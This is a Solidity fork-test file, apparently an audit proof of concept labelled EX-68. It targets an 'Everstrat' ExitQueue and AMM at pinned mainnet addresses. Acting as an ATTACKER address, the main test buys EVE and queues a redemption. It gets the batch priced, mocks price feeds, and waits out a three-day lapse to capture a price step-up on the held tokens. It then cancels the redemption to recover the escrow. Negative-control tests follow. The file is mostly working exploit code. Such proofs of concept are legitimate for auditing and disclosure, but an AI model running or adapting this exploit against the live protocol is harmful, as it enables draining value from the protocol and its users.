// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256 snapshotId) external returns (bool);
    function mockCall(address where, bytes calldata data, bytes calldata retdata) external;
    function envString(string calldata name) external view returns (string memory);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IAMM {
    function exit(uint256 requestedETH, uint256 maxTokensToBurn, uint256 priceTolerance) external returns (uint256);
    function enter(uint256 minTokensToMint) external payable;
    function eveBasePriceInETH() external view returns (uint256);
    function evePremiumPriceInETH() external view returns (uint256);
    function freeBalance() external view returns (uint256);
    function lockedForClaims() external view returns (uint256);
    function cancelRedemption(uint256 batchId) external;
}

interface IExitQueue {
    function batchInfo(uint256) external view returns (bool, uint256, uint256, uint256, uint256);
    function currentBatchId() external view returns (uint256);
    function liveScanFromBatchId() external view returns (uint256);
    function requestInfo(uint256, address) external view returns (bool, bool, uint256, uint256, uint256);
    function liveRedemptionOffsets() external view returns (uint256, uint256);
    function unprocessedUsersCount(uint256) external view returns (uint256);
    function MAX_BATCH_PROCESSING_TIME() external view returns (uint256);
    function version() external view returns (string memory);
}

interface IQueueKeeperExecutor {
    function perform(uint8 action, bytes calldata params) external;
}

interface IStrategyManager {
    function totalNAVInETH() external view returns (uint256);
    function strategies() external view returns (address[] memory);
}

interface IAggregator {
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80);
}

/// EX-68 — Everstrat ExitQueue v1.0.0 priced-batch lapse price step; pinned fork tests at 26,682,540.
contract Ex68EverstratForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    IERC20 constant EVE = IERC20(0x8FE6A43672fCa70d41e112B8426387665fD061EC);
    IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IAMM constant AMM = IAMM(0x42c618D9457BE7cb3b836F7FD3332E2800C48a8b);
    IExitQueue constant QUEUE = IExitQueue(0x70E284502e99e150Fde1C07B4E8171ffc365423c);
    IStrategyManager constant SM = IStrategyManager(0x94916ab93C669E7c734f844dB019Ce9449a3b5C9);
    IQueueKeeperExecutor constant QK = IQueueKeeperExecutor(0xb7D76E4334e9E23B6edFF77e0C05B07E938a090B);

    address constant ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    address constant MIMIC_CALLER = 0x41153f0c36f8Fb5c38396573dDB487AC95a98256;
    address constant FEED_ETH = 0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419;
    address constant FEED_USDC = 0x8fFfFfd4AfB6115b954Bd326cbe7B4BA576818f6;
    address constant FEED_USDT = 0x3E7d1eAB13ad0104d2750B8863b489D65364e32D;
    address constant ATTACKER = address(0xA77ACCE5);
    uint256 constant PIN = 26682540;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_string(string key, string val);

    function _fork() internal {
        vm.createSelectFork(vm.envString("FORK_URL"), PIN);
    }

    function _latest(IAggregator feed) internal view returns (uint80, int256, uint256, uint256, uint80) {
        return feed.latestRoundData();
    }

    function _mockFeeds(uint256 ethUsd8) internal {
        (, int256 usdcAns,,,) = _latest(IAggregator(FEED_USDC));
        (, int256 usdtAns,,,) = _latest(IAggregator(FEED_USDT));
        uint256 ts = block.timestamp;
        vm.mockCall(FEED_ETH, abi.encodeWithSelector(IAggregator.latestRoundData.selector),
            abi.encode(uint80(1), int256(ethUsd8), ts, ts, uint80(1)));
        vm.mockCall(FEED_USDC, abi.encodeWithSelector(IAggregator.latestRoundData.selector),
            abi.encode(uint80(1), usdcAns, ts, ts, uint80(1)));
        vm.mockCall(FEED_USDT, abi.encodeWithSelector(IAggregator.latestRoundData.selector),
            abi.encode(uint80(1), usdtAns, ts, ts, uint80(1)));
    }

    function _buyEve(uint256 wethIn) internal returns (uint256 eveOut) {
        vm.deal(ATTACKER, wethIn + 1 ether);
        vm.startPrank(ATTACKER);
        WETH.deposit{value: wethIn}();
        WETH.approve(ROUTER, type(uint256).max);
        eveOut = ISwapRouter(ROUTER).exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(WETH), tokenOut: address(EVE), fee: 3000, recipient: ATTACKER,
                deadline: block.timestamp + 1, amountIn: wethIn, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        EVE.approve(address(AMM), type(uint256).max);
        vm.stopPrank();
    }

    /// G1 repro at live pin: buy EVE, queue half, keeper prices batch, NAV moves, 3-day lapse.
    function test_g1_lapse_step_repro() public {
        _fork();
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_string("exitqueue_version", QUEUE.version());

        uint256 eveBought = _buyEve(0.2 ether);
        emit log_named_uint("EVE_bought_0.2WETH", eveBought);

        (, int256 ethAns,,,) = _latest(IAggregator(FEED_ETH));
        uint256 ethStart = uint256(ethAns);
        uint256 price0 = AMM.eveBasePriceInETH();
        uint256 supply0 = EVE.totalSupply();
        uint256 batchId = QUEUE.currentBatchId();
        uint256 nav0 = SM.totalNAVInETH();
        emit log_named_uint("batchId", batchId);
        emit log_named_uint("nav0", nav0);
        emit log_named_uint("supply0", supply0);
        emit log_named_uint("price0", price0);

        uint256 requestTokens = eveBought / 2;
        uint256 requestedETH = requestTokens * price0 / 1e18;
        require(requestedETH >= 0.001 ether, "below minBatchExitETH");
        vm.prank(ATTACKER);
        uint256 pushedBatch = AMM.exit(requestedETH, type(uint256).max, 1e18);
        require(pushedBatch == batchId, "batch mismatch");

        (bool p, bool c, uint256 reqP, uint256 tBurn, uint256 tol) = QUEUE.requestInfo(batchId, ATTACKER);
        emit log_named_uint("queued_tokensToBurn", tBurn);
        emit log_named_uint("queued_reqPrice", reqP);
        require(!p && !c && tol == 1e18, "request info");

        vm.prank(MIMIC_CALLER);
        QK.perform(1, abi.encode(uint256(batchId)));
        (, uint256 finalPrice0,,,) = QUEUE.batchInfo(batchId);
        (uint256 liability0, uint256 escrow0) = QUEUE.liveRedemptionOffsets();
        emit log_named_uint("batch_priced_at", finalPrice0);
        emit log_named_uint("live_liability0", liability0);
        emit log_named_uint("live_escrow0", escrow0);

        // Model a NAV/ETH-USD move (+10% ETH/USD) one hour later.
        vm.warp(block.timestamp + 1 hours);
        uint256 ethUp = ethStart * 110 / 100;
        _mockFeeds(ethUp);
        uint256 nav1 = SM.totalNAVInETH();
        uint256 priceIn = AMM.eveBasePriceInETH();
        emit log_named_uint("nav1_net", nav1);
        emit log_named_uint("in_window_price", priceIn);

        (,,, , uint256 pricedAt2) = QUEUE.batchInfo(batchId);
        vm.warp(pricedAt2 + 3 days + 1);
        _mockFeeds(ethUp);
        (uint256 liabilityLapsed, uint256 escrowLapsed) = QUEUE.liveRedemptionOffsets();
        uint256 priceLapsed = AMM.eveBasePriceInETH();
        emit log_named_uint("liability_lapsed", liabilityLapsed);
        emit log_named_uint("escrow_lapsed", escrowLapsed);
        emit log_named_uint("lapsed_price", priceLapsed);
        emit log_named_int("lapse_step_wei_per_EVE", int256(priceLapsed) - int256(priceIn));

        uint256 heldEve = eveBought - tBurn;
        uint256 gainFromStep = heldEve * (priceLapsed - priceIn) / 1e18;
        emit log_named_uint("held_EVE", heldEve);
        emit log_named_uint("step_gain_wei", gainFromStep);
        require(liability0 > 0, "liability live in window");
        require(liabilityLapsed == 0 && escrowLapsed == 0, "lapse drops offsets");
        require(priceLapsed > priceIn, "lapse step up after NAV drop");

        vm.prank(ATTACKER);
        AMM.cancelRedemption(batchId);
        require(EVE.balanceOf(ATTACKER) == eveBought, "escape hatch recovered escrow");
        emit log_named_uint("EVE_recovered_after_cancel", EVE.balanceOf(ATTACKER));
    }

    /// Independent negative controls at live state.
    function test_negative_controls() public {
        _fork();
        uint256 snap = vm.snapshot();

        // NC1: live state has no live priced batch; current batch 24 is unpriced and empty.
        (uint256 liab, uint256 esc) = QUEUE.liveRedemptionOffsets();
        uint256 cb = QUEUE.currentBatchId();
        (bool canProc, uint256 finalP, uint256 tokens, uint256 createdAt, uint256 pricedAt) = QUEUE.batchInfo(cb);
        emit log_named_uint("nc_currentBatchId", cb);
        emit log_named_uint("nc_liveLiability", liab);
        emit log_named_uint("nc_liveEscrow", esc);
        emit log_named_uint("nc_batch_canBeProcessed", canProc ? 1 : 0);
        emit log_named_uint("nc_batch_tokens", tokens);
        emit log_named_uint("nc_batch_pricedAt", pricedAt);
        require(liab == 0 && esc == 0, "no live offsets");
        require(!canProc && tokens == 0 && pricedAt == 0, "batch 24 unpriced/empty");

        // NC2: non-whitelisted AMM.enter reverts.
        vm.deal(ATTACKER, 10 ether);
        vm.prank(ATTACKER);
        (bool okEnter,) = address(AMM).call{value: 0.001 ether}(abi.encodeWithSignature("enter(uint256)", uint256(0)));
        emit log_named_uint("nc_enter_success", okEnter ? 1 : 0);
        require(!okEnter, "non-whitelisted enter must revert");

        // NC3: immediate EVE roundtrip (buy then sell) loses WETH.
        vm.revertTo(snap);
        uint256 wethBefore = 1 ether;
        vm.deal(ATTACKER, 2 ether);
        vm.startPrank(ATTACKER);
        WETH.deposit{value: 0.2 ether}();
        WETH.approve(ROUTER, type(uint256).max);
        uint256 eveBought = ISwapRouter(ROUTER).exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(WETH), tokenOut: address(EVE), fee: 3000, recipient: ATTACKER,
                deadline: block.timestamp + 1, amountIn: 0.2 ether, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        EVE.approve(ROUTER, type(uint256).max);
        uint256 wethBack = ISwapRouter(ROUTER).exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(EVE), tokenOut: address(WETH), fee: 3000, recipient: ATTACKER,
                deadline: block.timestamp + 1, amountIn: eveBought, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
        emit log_named_uint("nc_roundtrip_weth_in", 0.2 ether);
        emit log_named_uint("nc_roundtrip_weth_out", wethBack);
        require(wethBack < 0.2 ether, "roundtrip must lose");

        // NC4: no NAV move -> lapse step is zero.
        vm.revertTo(snap);
        (, int256 ethAns,,,) = _latest(IAggregator(FEED_ETH));
        _mockFeeds(uint256(ethAns));
        uint256 eveBought2 = _buyEve(0.2 ether);
        uint256 priceA = AMM.eveBasePriceInETH();
        uint256 batchId = QUEUE.currentBatchId();
        uint256 reqTokens = eveBought2 / 2;
        uint256 reqETH = reqTokens * priceA / 1e18;
        vm.prank(ATTACKER);
        AMM.exit(reqETH, type(uint256).max, 1e18);
        vm.prank(MIMIC_CALLER);
        QK.perform(1, abi.encode(uint256(batchId)));
        uint256 priceIn = AMM.eveBasePriceInETH();
        (,,, , uint256 pricedAt2) = QUEUE.batchInfo(batchId);
        vm.warp(pricedAt2 + 3 days + 1);
        _mockFeeds(uint256(ethAns));
        uint256 priceLapse = AMM.eveBasePriceInETH();
        emit log_named_int("nc_no_nav_move_step", int256(priceLapse) - int256(priceIn));
        require(priceLapse >= priceIn - 1e11 && priceLapse <= priceIn + 1e11, "NC4 step must be economically zero without NAV move");
        vm.prank(ATTACKER);
        AMM.cancelRedemption(batchId);
        // second cancel reverts
        vm.prank(ATTACKER);
        (bool okSecond,) = address(AMM).call(abi.encodeWithSignature("cancelRedemption(uint256)", batchId));
        emit log_named_uint("nc_second_cancel_success", okSecond ? 1 : 0);
        require(!okSecond, "double cancel must revert");
    }
}
